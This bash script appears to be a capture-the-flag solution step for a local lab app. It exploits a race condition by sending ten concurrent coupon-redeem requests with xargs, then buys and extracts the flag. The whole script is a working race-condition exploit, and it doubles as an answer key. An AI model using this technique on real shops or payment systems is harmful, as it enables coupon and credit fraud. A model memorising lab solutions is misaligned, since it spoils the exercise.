#!/usr/bin/env bash
# 30 Race condition from a Kali terminal: fire 10 redeem requests at once with xargs -P (or curl --parallel).
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
T=http://localhost:5000
curl -s -X POST $T/race/reset >/dev/null
echo "[*] sequential: $(curl -s -X POST -d code=WELCOME10 $T/race/redeem) / $(curl -s -X POST -d code=WELCOME10 $T/race/redeem)"
curl -s -X POST $T/race/reset >/dev/null
seq 10 | xargs -P 10 -I{} curl -s -o /dev/null -w '%{http_code}\n' -X POST -d code=WELCOME10 $T/race/redeem | sort | uniq -c
curl -s $T/race/buy-flag | tee /tmp/wk/w30; echo
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/wk/w30 | head -1)"
